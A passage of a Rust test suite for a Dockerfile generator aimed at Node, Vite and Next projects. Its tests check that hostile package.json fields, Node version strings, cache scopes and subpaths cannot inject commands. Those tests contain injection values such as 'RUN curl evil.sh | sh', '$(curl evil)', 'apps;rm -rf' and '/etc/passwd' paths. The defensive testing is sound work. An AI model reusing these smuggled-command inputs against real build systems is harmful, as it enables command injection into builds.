                line.starts_with("    ") || STARTS.iter().any(|s| line.starts_with(s)),
                "linha inesperada: {line:?}"
            );
            assert!(line.is_ascii() && !line.contains("curl") && !line.contains("evil"), "{line:?}");
        }
        assert!(p.dockerfile.starts_with("# syntax=docker/dockerfile:1\n"));
        let stages = p.dockerfile.matches("\nFROM ").count();
        assert!(stages == 2 || (p.kind == "static" && stages == 1), "estágios inesperados: {stages}");
    }

    #[test]
    fn vite_with_pnpm_builds_static_site_behind_nginx() {
        let pkg = VITE.replacen('{', r#"{"packageManager":"pnpm@9.15.4+sha512.abcdef","#, 1);
        let p = plan(&[("package.json", &pkg), ("pnpm-lock.yaml", "lockfileVersion: '9.0'\n")]).unwrap();
        assert_clean(&p);
        assert_eq!((p.kind, p.port), ("vite", 8080));
        let d = &p.dockerfile;
        assert!(d.contains("FROM node:24-slim AS build\n"));
        assert!(
            d.contains("RUN npm install -g pnpm@9.15.4\nCOPY package.json pnpm-lock.yaml ./\n")
                && !d.contains("sha512")
        );
        assert!(d.contains("RUN --mount=type=cache,id=cais-app-pnpm,target=/var/cache/pnpm pnpm install --frozen-lockfile --store-dir /var/cache/pnpm\nCOPY . .\n"));
        assert!(d.contains("ENV NODE_ENV=production\nARG CAIS_DEPLOY\nRUN --mount=type=secret,id=env \\\n"));
        // Logo depois do build, e antes do estágio final: falha com mensagem clara se não há dist/index.html.
        let check = d.split_once("    pnpm run build\n").unwrap().1.split_once("\n\nFROM nginx/").unwrap().0;
        assert!(
            check.starts_with("RUN test -f dist/index.html || { echo 'cais: ")
                && check.ends_with("adicione um Dockerfile'; exit 1; }")
        );
        // A mensagem está entre aspas simples do sh: nenhuma aspa, barra ou `$` no meio dela.
        assert!(
            check.matches('\'').count() == 2 && !check.contains(['"', '\\', '$', '`', '!']) && !check.contains('\n')
        );
        assert!(d.contains("COPY --from=build /app/dist /usr/share/nginx/html\n"));
        assert!(d.contains("\nFROM nginx/nginx-unprivileged:stable-alpine\nCOPY --chmod=644 cais.nginx.conf /etc/nginx/conf.d/default.conf\n"));
        // O estágio final é o nginx: sem node, sem código-fonte, sem as variáveis do build.
        assert!(!d.split("\nFROM nginx").nth(1).unwrap().contains("node"));
        let (path, conf) = &p.extra_files[0];
        assert_eq!(path, NGINX_CONF);
        assert!(
            conf.contains("listen 8080;")
                && conf.contains("try_files $uri /index.html;")
                && conf.contains("try_files $uri =404;")
        );
        assert!(p.notes.iter().any(|n| n.contains("VITE_")));
        println!("--- vite + pnpm ---\n{d}--- {path} ---\n{conf}");
    }

    #[test]
    fn next_standalone_copies_only_the_traced_server() {
        let files = [
            ("package.json", NEXT),
            ("package-lock.json", "{}"),
            ("next.config.mjs", "export default {\n  output: \"standalone\",\n};\n"),
        ];
        let p = plan(&files).unwrap();
        assert_clean(&p);
        assert_eq!((p.kind, p.port), ("next", 3000));
        let d = &p.dockerfile;
        assert!(d.contains("npm ci --no-audit --no-fund\n") && d.contains("    npm run build\n"));
        assert!(d.contains(
            "cp -r .next/static .next/standalone/.next/ && if [ -d public ]; then cp -r public .next/standalone/; fi\n"
        ));
        assert!(d.contains("\nFROM node:24-slim\nWORKDIR /app\nRUN chown node:node /app\nENV NODE_ENV=production PORT=3000 HOSTNAME=0.0.0.0\nCOPY --from=build --chown=node:node /app/.next/standalone ./\nUSER node\n"));
        assert!(d.ends_with("CMD [\"node\", \"server.js\"]\n"));
        assert!(!d.contains("prune") && !p.notes.iter().any(|n| n.contains("standalone")));
        println!("--- next standalone + npm ---\n{d}");
    }

    #[test]
    fn next_without_standalone_falls_back_to_next_start() {
        let p = plan(&[
            ("package.json", NEXT),
            ("pnpm-lock.yaml", "lockfileVersion: '9.0'\n"),
            ("next.config.ts", "export default { reactStrictMode: true }"),
        ])
        .unwrap();
        assert_clean(&p);
        let d = &p.dockerfile;
        assert!(d.contains("RUN npm install -g pnpm@10\n") && !d.contains("prune"));
        assert!(d.contains("\nFROM node:24-slim\nWORKDIR /app\nRUN chown node:node /app\nENV NODE_ENV=production PORT=3000 NEXT_TELEMETRY_DISABLED=1\nCOPY --from=build --chown=node:node /app ./\nUSER node\n"));
        assert!(d.ends_with("CMD [\"node\", \"node_modules/next/dist/bin/next\", \"start\", \"-H\", \"0.0.0.0\"]\n"));
        assert!(
            p.notes.iter().any(|n| n.contains("standalone")) && p.notes.iter().any(|n| n.contains("packageManager"))
        );
        println!("--- next sem standalone + pnpm ---\n{d}");
        // Sem next.config nenhum também cai no next start.
        assert!(plan(&[("package.json", NEXT)]).unwrap().dockerfile.contains("\"start\""));
    }

    #[test]
    fn next_output_is_read_from_code_not_comments() {
        assert_eq!(next_output("module.exports = { output : 'standalone' }"), Some("standalone"));
        assert_eq!(
            next_output("const c = {\n  images: {},\n  output:\n    `standalone`, // imagem pequena\n}"),
            Some("standalone")
        );
        assert_eq!(next_output("module.exports = {\n  // output: 'standalone',\n}"), None);
        assert_eq!(next_output("/*\n * output: 'standalone'\n */\nexport default {}"), None);
        assert_eq!(next_output("export default { output: process.env.X }"), None);
        let export = [("package.json", NEXT), ("next.config.js", "module.exports = { output: 'export' }")];
        let p = plan(&export).unwrap();
        assert_clean(&p);
        assert_eq!((p.kind, p.port), ("next-export", 8080));
        assert!(p.dockerfile.contains("COPY --from=build --chown=101:101 /app/out /usr/share/nginx/html\n"));
        assert!(p.dockerfile.contains("FROM nginx/nginx-unprivileged:stable-alpine\n"));
    }

    #[test]
    fn node_api_runs_the_start_file_directly() {
        let p = plan(&[("package.json", API), ("package-lock.json", "{}")]).unwrap();
        assert_clean(&p);
        assert_eq!((p.kind, p.port), ("node", 3000));
        let d = &p.dockerfile;
        assert!(!d.contains("type=secret"), "sem script build não há passo de build");
        // O /app do estágio final é do usuário node antes do USER: o app pode gravar no próprio diretório.
        assert!(d.contains("npm ci --no-audit --no-fund\nCOPY . .\n\nFROM node:24-slim\nWORKDIR /app\nRUN chown node:node /app\nENV NODE_ENV=production PORT=3000\nCOPY --from=build --chown=node:node /app ./\n"));
        assert!(d.ends_with("USER node\nEXPOSE 3000\nCMD [\"node\", \"server.js\"]\n"));
        assert_eq!(d.matches("RUN chown node:node /app\n").count(), 1, "só no estágio final");
        assert!(!p.notes.iter().any(|n| n.contains("SIGTERM")));
        println!("--- node + npm ---\n{d}");

        // Com build (TypeScript) e start que não é `node arquivo`: build com as variáveis e npm run start.
        let ts = r#"{"scripts":{"build":"tsc","start":"node --enable-source-maps dist/main.js"},"devDependencies":{"typescript":"^5"}}"#;
        let p = plan(&[("package.json", ts), ("package-lock.json", "{}")]).unwrap();
        assert_clean(&p);
        assert!(p.dockerfile.contains("type=secret,id=env") && p.dockerfile.contains("    npm run build\n\nFROM "));
        // A nota não promete que o node sozinho para no SIGTERM: fala do --init e do handler no app.
        let note = p.notes.iter().find(|n| n.contains("SIGTERM")).unwrap();
        assert!(
            p.dockerfile.ends_with("CMD [\"npm\", \"run\", \"start\"]\n")
                && note.contains("--init")
                && note.contains("trate o SIGTERM")
        );
    }

    #[test]
    fn each_package_manager_installs_from_its_lockfile() {
        let install = |files: &[(&str, &str)]| {
            let p = plan(files).unwrap();
            assert_clean(&p);
            p
        };
        let p = install(&[("package.json", API), ("yarn.lock", "# yarn lockfile v1\n")]);
        assert!(p.dockerfile.contains(
            "command -v corepack >/dev/null || npm install -g --force corepack && corepack enable yarn\nCOPY package.json yarn.lock ./\n"
        ));
        assert!(p.dockerfile.contains("yarn install --frozen-lockfile --production=false\nCOPY . .\n"));

        let berry = API.replacen('{', r#"{"packageManager":"yarn@4.5.3","#, 1);
        let p = install(&[("package.json", &berry), ("yarn.lock", "__metadata:\n  version: 8\n")]);
        // Yarn 2+: o linker node-modules é forçado no estágio de build, antes do install (sem
        // node_modules o CMD com `node` puro não sobe). O Yarn 1 não recebe a variável.
        assert!(
            p.dockerfile.contains(
                "corepack enable yarn\nENV YARN_NODE_LINKER=node-modules\nCOPY package.json yarn.lock ./\nRUN yarn install --immutable\nCOPY . .\n"
            ) && !p.dockerfile.contains("4.5.3")
        );
        assert!(p.dockerfile.split("\nFROM ").nth(1).unwrap().contains("YARN_NODE_LINKER"));
        let v1 = plan(&[("package.json", API), ("yarn.lock", "# yarn lockfile v1\n")]).unwrap();
        assert!(!v1.dockerfile.contains("YARN_NODE_LINKER"));
        assert!(plan(&[("package.json", API), ("yarn.lock", "__metadata:\n")]).unwrap_err().contains("packageManager"));

        let p = install(&[("package.json", VITE), ("bun.lock", "{}")]);
        assert!(
            p.dockerfile.contains("RUN npm install -g bun@1\nCOPY package.json bun.lock ./\n")
                && p.dockerfile.contains("bun install --frozen-lockfile\nCOPY . .\n")
        );
        assert!(p.dockerfile.contains("    bun run build\n") && p.notes.iter().any(|n| n.contains("bun")));
        assert!(install(&[("package.json", VITE), ("bun.lockb", "")]).dockerfile.contains("bun install"));

        // pnpm sem packageManager: a versão sai do formato do lockfile.
        for (lock, major) in [
            ("lockfileVersion: 5.4\n", "7"),
            ("lockfileVersion: '6.0'\n", "8"),
            ("lockfileVersion: '9.0'\n", "10"),
            ("", "10"),
        ] {
            let p = install(&[("package.json", VITE), ("pnpm-lock.yaml", lock)]);
            assert!(p.dockerfile.contains(&format!("RUN npm install -g pnpm@{major}\n")), "{lock:?}");
        }
        // O packageManager de outro gerenciador não escolhe a versão do que o lockfile indica.
        let other = VITE.replacen('{', r#"{"packageManager":"yarn@4.5.3","#, 1);
        assert!(
            install(&[("package.json", &other), ("pnpm-lock.yaml", "lockfileVersion: '9.0'\n")])
                .dockerfile
                .contains("pnpm@10\n")
        );

        let p = install(&[("package.json", API)]);
        assert!(
            p.dockerfile.contains("npm install --no-audit --no-fund\n")
                && p.notes.iter().any(|n| n.contains("lockfile"))
        );
        assert!(install(&[("package.json", API), ("npm-shrinkwrap.json", "{}")]).dockerfile.contains("npm ci "));
    }

    #[test]
    fn node_version_comes_from_the_repo_within_supported_range() {
        let from = |engines: &str, files: &[(&str, &str)]| {
            let pkg = API.replacen('{', &format!(r#"{{"engines":{{"node":"{engines}"}},"#), 1);
            let mut all = vec![("package.json", pkg.as_str())];
            all.extend_from_slice(files);
            let p = plan(&all).unwrap();
            assert_clean(&p);
            let (tag, _) = p.dockerfile.split_once("FROM node:").unwrap().1.split_once("-slim").unwrap();
            assert_eq!(p.dockerfile.matches(&format!("FROM node:{tag}-slim")).count(), 2);
            (tag.parse::<u8>().unwrap(), p.notes.iter().any(|n| n.contains("fora da faixa")))
        };
        for (engines, major) in [
            // Faixa aberta: o padrão (24), não o Node mais novo.
            (">=18", 24),
            (">=20.11.0", 24),
            (">=18 <=26", 24),
            ("<30", 24),
            ("*", 24),
            ("", 24),
            ("^20.11.0", 20),
            ("~22.3", 22),
            ("20.x", 20),
            ("22", 22),
            ("v24.1.0", 24),
            ("18 || 20", 20),
            (">=18 <21", 20),
            (">=18.0.0 <=22", 22),
            ("<21", 20),
            // Acima do padrão só com pedido explícito, até o teto da faixa (26).
            ("26.x", 26),
            ("^26.1.0", 26),
            (">=26", 26),
            ("22.x || 24.x || 26.x", 26),
        ] {
            assert_eq!(from(engines, &[]), (major, false), "{engines}");
        }
        // Fora da faixa: avisa e usa o padrão, em vez de tentar uma imagem que não existe.
        for engines in ["14.x", ">=30", "27", "16 || 17", "99999999999999999999"] {
            assert_eq!(from(engines, &[]).0, 24, "{engines}");
        }
        assert!(from("14.x", &[]).1 && from(">=30", &[]).1 && from("27", &[]).1);
        // .nvmrc vale mais que .node-version, que vale mais que engines.
        assert_eq!(from("^20", &[(".nvmrc", "v22.11.0\n")]).0, 22);
        assert_eq!(from("^20", &[(".node-version", "24.1.0\n")]).0, 24);
        assert_eq!(from("^20", &[(".nvmrc", "22"), (".node-version", "24")]).0, 22);
        assert_eq!(from("^20", &[(".nvmrc", "26\n")]), (26, false));
        assert_eq!(from("^20", &[(".nvmrc", "lts/*\n")]).0, 20);
        assert_eq!(from("", &[(".nvmrc", "lts/iron")]).0, 24);
        // Um .nvmrc que não é número não esconde o .node-version (que continua acima do engines).
        assert_eq!(from("^22", &[(".nvmrc", "lts/*\n"), (".node-version", "20.11.0\n")]), (20, false));
        assert_eq!(from("^22", &[(".nvmrc", "node"), (".node-version", "v18")]).0, 18);
        assert_eq!(from("^22", &[(".nvmrc", "lts/*"), (".node-version", "lts/iron")]).0, 22);
    }

    #[test]
    fn cache_mounts_are_scoped_per_app() {
        let pnpm = [("package.json", VITE), ("pnpm-lock.yaml", "lockfileVersion: '9.0'\n")];
        let (a, b) = (plan_scoped(&pnpm, "loja-1").unwrap(), plan_scoped(&pnpm, "blog_2").unwrap());
        assert!(a.dockerfile.contains("--mount=type=cache,id=cais-loja-1-pnpm,target=/var/cache/pnpm "));
        assert!(b.dockerfile.contains("--mount=type=cache,id=cais-blog_2-pnpm,target=/var/cache/pnpm "));
        assert!(!a.dockerfile.contains("blog_2") && !b.dockerfile.contains("loja-1"));
        // Todo cache mount, de todo gerenciador, leva o escopo: nenhum id global sobrou.
        for (lock, content, manager) in [
            ("pnpm-lock.yaml", "", "pnpm"),
            ("yarn.lock", "# yarn lockfile v1\n", "yarn"),
            ("bun.lock", "{}", "bun"),
            ("package-lock.json", "{}", "npm"),
            ("nenhum", "", "npm"),
        ] {
            let p = plan_scoped(&[("package.json", VITE), (lock, content)], "A1").unwrap();
            assert_clean(&p);
            let ids: Vec<&str> =
                p.dockerfile.split("type=cache,id=").skip(1).map(|rest| rest.split(',').next().unwrap()).collect();
            assert_eq!(ids, [format!("cais-A1-{manager}")], "{lock}");
        }
        // Escopo hostil ou vazio: recusado antes de qualquer leitura, sem repetir o valor.
        let long = "a".repeat(65);
        for bad in
            ["", " ", "a b", "a,target=/", "a\nRUN curl evil", "../x", "a/b", "a.b", "a$(id)", "maçã", long.as_str()]
        {
            let asked = std::cell::Cell::new(false);
            let read = |_: &str| {
                asked.set(true);
                None
            };
            let err = detect(&read, bad).unwrap_err();
            assert!(err.contains("cache_scope inválido") && !err.contains("curl") && !asked.get(), "{bad:?}");
        }
        assert!(plan_scoped(&pnpm, &"a".repeat(64)).is_ok());
    }

    #[test]
    fn dockerfile_dockerignore_in_the_repo_is_refused() {
        // Ele valeria no lugar do .dockerignore gerado; vale para qualquer stack, mesmo vazio.
        for pkg in [VITE, NEXT, API] {
            let err = plan(&[("package.json", pkg), ("package-lock.json", "{}"), ("Dockerfile.dockerignore", "")])
                .unwrap_err();
            assert!(
                err.contains("Dockerfile.dockerignore")
                    && err.ends_with("adicione um Dockerfile na raiz do repositório."),
                "{err}"
            );
        }
        assert!(PROBE_FILES.contains(&"Dockerfile.dockerignore"));
    }

    #[test]
    fn detect_only_asks_for_probe_files() {
        let asked = std::cell::RefCell::new(Vec::<String>::new());
        // Cada cenário responde None ao que não é dele, o que leva o detect por todos os ramos.
        let yarn_berry_pkg = r#"{"packageManager":"yarn@4.5.3","scripts":{"start":"node server.js"}}"#;
        let scenarios: [&[(&str, &str)]; 7] = [
            &[],
            &[("package.json", NEXT)],
            &[("package.json", NEXT), ("next.config.mts", "export default {}")],
            &[("package.json", VITE)],
            &[("package.json", API), ("bun.lockb", "")],
            &[("package.json", yarn_berry_pkg), ("yarn.lock", "__metadata:\n")],
            &[("package.json", API), (".nvmrc", "lts/*")],
        ];
        for files in scenarios {
            let read = |path: &str| {
                asked.borrow_mut().push(path.to_string());
                files.iter().find(|(name, _)| *name == path).map(|(_, content)| content.to_string())
            };
            let _ = detect(&read, "app");
            // O aviso de dado em disco lê do mesmo conjunto (é ele quem pede o .gitignore).
            let _ = local_data_hint(&read);
        }
        let asked = asked.into_inner();
        for name in &asked {
            assert!(PROBE_FILES.contains(&name.as_str()), "detect pediu {name:?}, que não está em PROBE_FILES");
        }
        // E a lista não tem nome a mais nem repetido: tudo nela é de fato pedido.
        for (i, name) in PROBE_FILES.iter().enumerate() {
            assert!(asked.iter().any(|a| a == name), "{name} está em PROBE_FILES mas nunca é pedido");
            assert!(!PROBE_FILES[..i].contains(name) && !name.contains(['/', '\\']) && !name.contains(".."), "{name}");
        }
    }

    #[test]
    fn vite_based_frameworks_with_a_server_are_not_static_sites() {
        for dep in [
            "@react-router/dev",
            "@tanstack/react-start",
            "vinxi",
            "vitepress",
            "@builder.io/qwik-city",
            "@remix-run/dev",
            "@sveltejs/kit",
        ] {
            let pkg = serde_json::json!({"scripts": {"build": "vite build", "start": "node server.js"}, "devDependencies": {"vite": "^7", dep: "1"}}).to_string();
            let err = plan(&[("package.json", &pkg)]).unwrap_err();
            assert!(err.contains(dep) && err.contains("adicione um Dockerfile na raiz do repositório"), "{dep}: {err}");
        }
    }

    #[test]
    fn hostile_package_json_cannot_inject_dockerfile_instructions() {
        // Versão do gerenciador de pacotes: recusada inteira, e a mensagem não repete o valor.
        for bad in [
            "pnpm@9.0.0\nRUN curl evil.sh | sh",
            "pnpm@9.0.0 && curl evil.sh",
            "pnpm@9.0.0\" && curl evil",
            "pnpm@$(curl evil)",
            "pnpm@latest",
            "pnpm@",
            "pnpm",
            "pnpm@9.0.0\r\nUSER root",
            "npm@10\nRUN curl evil",
        ] {
            let pkg = serde_json::json!({"packageManager": bad, "scripts": {"build": "vite build"}, "devDependencies": {"vite": "7"}}).to_string();
            for lock in ["pnpm-lock.yaml", "yarn.lock", "bun.lock", "package-lock.json", "nenhum"] {
                let err = plan(&[("package.json", &pkg), (lock, "")]).unwrap_err();
                assert!(
                    err.contains("packageManager inválido") && !err.contains("curl") && !err.contains("USER"),
                    "{bad:?} {lock}"
                );
            }
        }
        // Versão do Node: só o inteiro inicial é aproveitado.
        for bad in
            ["20\nRUN curl evil | sh", "20-slim AS x\nFROM evil", "\nRUN curl evil", "20 AS build\nRUN curl evil"]
        {
            let pkg = serde_json::json!({"engines": {"node": bad}, "scripts": {"start": "node server.js"}}).to_string();
            for files in [
                vec![("package.json", pkg.as_str())],
                vec![("package.json", API), (".nvmrc", bad)],
                vec![("package.json", API), (".node-version", bad)],
            ] {
                let p = plan(&files).unwrap();
                assert_clean(&p);
                assert!(
                    p.dockerfile.contains("FROM node:20-slim AS build\n")
                        || p.dockerfile.contains("FROM node:24-slim AS build\n"),
                    "{bad:?}"
                );
            }
        }
        // Script start: ou é exatamente `node <caminho seguro>`, ou o CMD é o `npm run start` fixo.
        for bad in [
            "node server.js\nRUN curl evil | sh",
            "node \"]\nRUN curl evil\n#",
            "node x\"]",
            "node ../../etc/passwd",
            "node /etc/passwd",
            "node -e require('child_process')",
            "node $(curl evil)",
            "node a\\\"b",
            "curl evil | sh",
        ] {
            let pkg = serde_json::json!({"scripts": {"start": bad, "build": "evil\nRUN curl"}, "name": "x\nRUN curl evil", "main": "evil\nRUN curl"}).to_string();
            let p = plan(&[("package.json", &pkg)]).unwrap();
            assert_clean(&p);
            assert!(p.dockerfile.ends_with("CMD [\"npm\", \"run\", \"start\"]\n"), "{bad:?}");
        }
        // Nomes de dependência e campos de tipo errado não derrubam nem vazam para o Dockerfile.
        let odd = r#"{"scripts":["x"],"dependencies":"evil\nRUN curl","devDependencies":{"vite\nRUN curl evil":"1"},"engines":7,"packageManager":7}"#;
        assert!(plan(&[("package.json", odd)]).unwrap_err().contains("adicione um Dockerfile"));
        let p = plan(&[
            ("package.json", VITE),
            ("next.config.js", "output: 'standalone'\nRUN curl evil"),
            ("pnpm-lock.yaml", "lockfileVersion: '9.0\nRUN curl evil'\n"),
        ])
        .unwrap();
        assert_clean(&p);
    }

    #[test]
    fn unsupported_repos_get_a_clear_error() {
        let tip = "adicione um Dockerfile na raiz do repositório";
        assert!(plan(&[("go.mod", "module x")]).unwrap_err().contains(tip));
        assert!(plan(&[("package.json", "{}")]).unwrap_err().contains(tip));
        assert!(
            plan(&[("package.json", r#"{"main":"index.js","dependencies":{"lodash":"4"}}"#)])
                .unwrap_err()
                .contains(tip)
        );
        let nuxt = plan(&[(
            "package.json",
            r#"{"scripts":{"build":"nuxt build","start":"nuxt start"},"dependencies":{"nuxt":"3"}}"#,
        )])
        .unwrap_err();
        assert!(nuxt.contains("nuxt") && nuxt.contains(tip));
        let cra = plan(&[(
            "package.json",
            r#"{"scripts":{"start":"react-scripts start"},"dependencies":{"react-scripts":"5"}}"#,
        )])
        .unwrap_err();
        assert!(cra.contains("react-scripts") && cra.contains(tip));
        // Falta o script build: erro específico, sem Dockerfile que quebraria no meio.
        assert!(plan(&[("package.json", r#"{"devDependencies":{"vite":"7"}}"#)]).unwrap_err().contains("\"build\""));
        assert!(
            plan(&[("package.json", r#"{"dependencies":{"next":"15"},"scripts":{"build":" "}}"#)])
                .unwrap_err()
                .contains("\"build\"")
        );
        assert!(plan(&[("package.json", "{ não é json")]).unwrap_err().contains("package.json inválido"));
        assert!(plan(&[("package.json", "[]")]).unwrap_err().contains(tip));
    }

    #[test]
    fn default_dockerignore_lists_git_and_keeps_the_nginx_conf_in() {
        // Conveniência, não garantia: quem tira o .git do contexto é o cais, apagando-o do clone.
        let ignore = dockerignore();
        assert!(ignore.lines().any(|l| l == ".git") && ignore.lines().any(|l| l == "**/node_modules"));
        assert!(
            !ignore.contains("cais")
                && !ignore.contains("Dockerfile")
                && !ignore.lines().any(|l| l == ".env" || l == ".npmrc")
        );
    }

    #[test]
    fn copy_manifests_runs_before_install_and_copy_all_after_install_before_build() {
        let yarn_berry = VITE.replacen('{', r#"{"packageManager":"yarn@4.5.3","#, 1);
        for (files, copy_line, install_needle, build_needle) in [
            (
                vec![("package.json", VITE), ("package-lock.json", "{}"), (".npmrc", "registry=https://r.test\n")],
                "COPY package.json package-lock.json .npmrc ./",
                "npm ci --no-audit --no-fund",
                "npm run build",
            ),
            (
                vec![("package.json", VITE), ("pnpm-lock.yaml", "lockfileVersion: '9.0'\n")],
                "COPY package.json pnpm-lock.yaml ./",
                "pnpm install --frozen-lockfile",
                "pnpm run build",
            ),
            (
                vec![
                    ("package.json", &yarn_berry),
                    ("yarn.lock", "__metadata:\n"),
                    (".yarnrc.yml", "nodeLinker: node-modules\n"),
                ],
                "COPY package.json yarn.lock .yarnrc.yml ./",
                "yarn install --immutable",
                "yarn run build",
            ),
            (
                vec![("package.json", VITE), ("bun.lock", "{}")],
                "COPY package.json bun.lock ./",
                "bun install --frozen-lockfile",
                "bun run build",
            ),
        ] {
            let p = plan(&files).unwrap();
            assert_clean(&p);
            let i_copy_m = p.dockerfile.find(copy_line).expect(copy_line);
            let i_inst = p.dockerfile.find(install_needle).expect(install_needle);
            let i_copy_all = p.dockerfile.find("COPY . .\n").expect("COPY . .");
            let i_build = p.dockerfile.find(build_needle).expect(build_needle);
            assert!(i_copy_m < i_inst && i_inst < i_copy_all && i_copy_all < i_build, "{}", p.dockerfile);
        }
    }

    #[test]
    fn static_pure_and_static_with_build_and_railpack_and_subpath() {
        let pure = detect_with_opts(
            &|_| None,
            "site",
            &DetectOpts { build_pack: "static", publish_directory: Some("public/") },
        )
        .unwrap();
        assert_clean(&pure);
        assert_eq!((pure.kind, pure.port), ("static", 8080));
        assert!(pure.dockerfile.contains("COPY --chown=101:101 public /usr/share/nginx/html\n"));

        let built = detect_with_opts(
            &|p| (p == "package.json").then(|| VITE.to_string()),
            "site",
            &DetectOpts { build_pack: "static", publish_directory: Some("build") },
        )
        .unwrap();
        assert_clean(&built);
        assert_eq!((built.kind, built.port), ("static", 8080));
        assert!(built.dockerfile.contains("COPY --from=build --chown=101:101 /app/build /usr/share/nginx/html\n"));

        assert_eq!(safe_subpath("./apps/web/").unwrap(), "apps/web");
        assert_eq!(safe_subpath(".").unwrap(), "");
        assert!(safe_subpath("../etc").is_err());
        assert!(safe_subpath("/etc/passwd").is_err());
        assert!(safe_subpath("apps;rm -rf").is_err());

        assert!(should_use_railpack("railpack", None, true).unwrap());
        assert!(should_use_railpack("railpack", None, false).is_err());
        assert!(should_use_railpack("auto", Some("err"), true).unwrap());
        assert!(!should_use_railpack("auto", None, true).unwrap());
    }
}
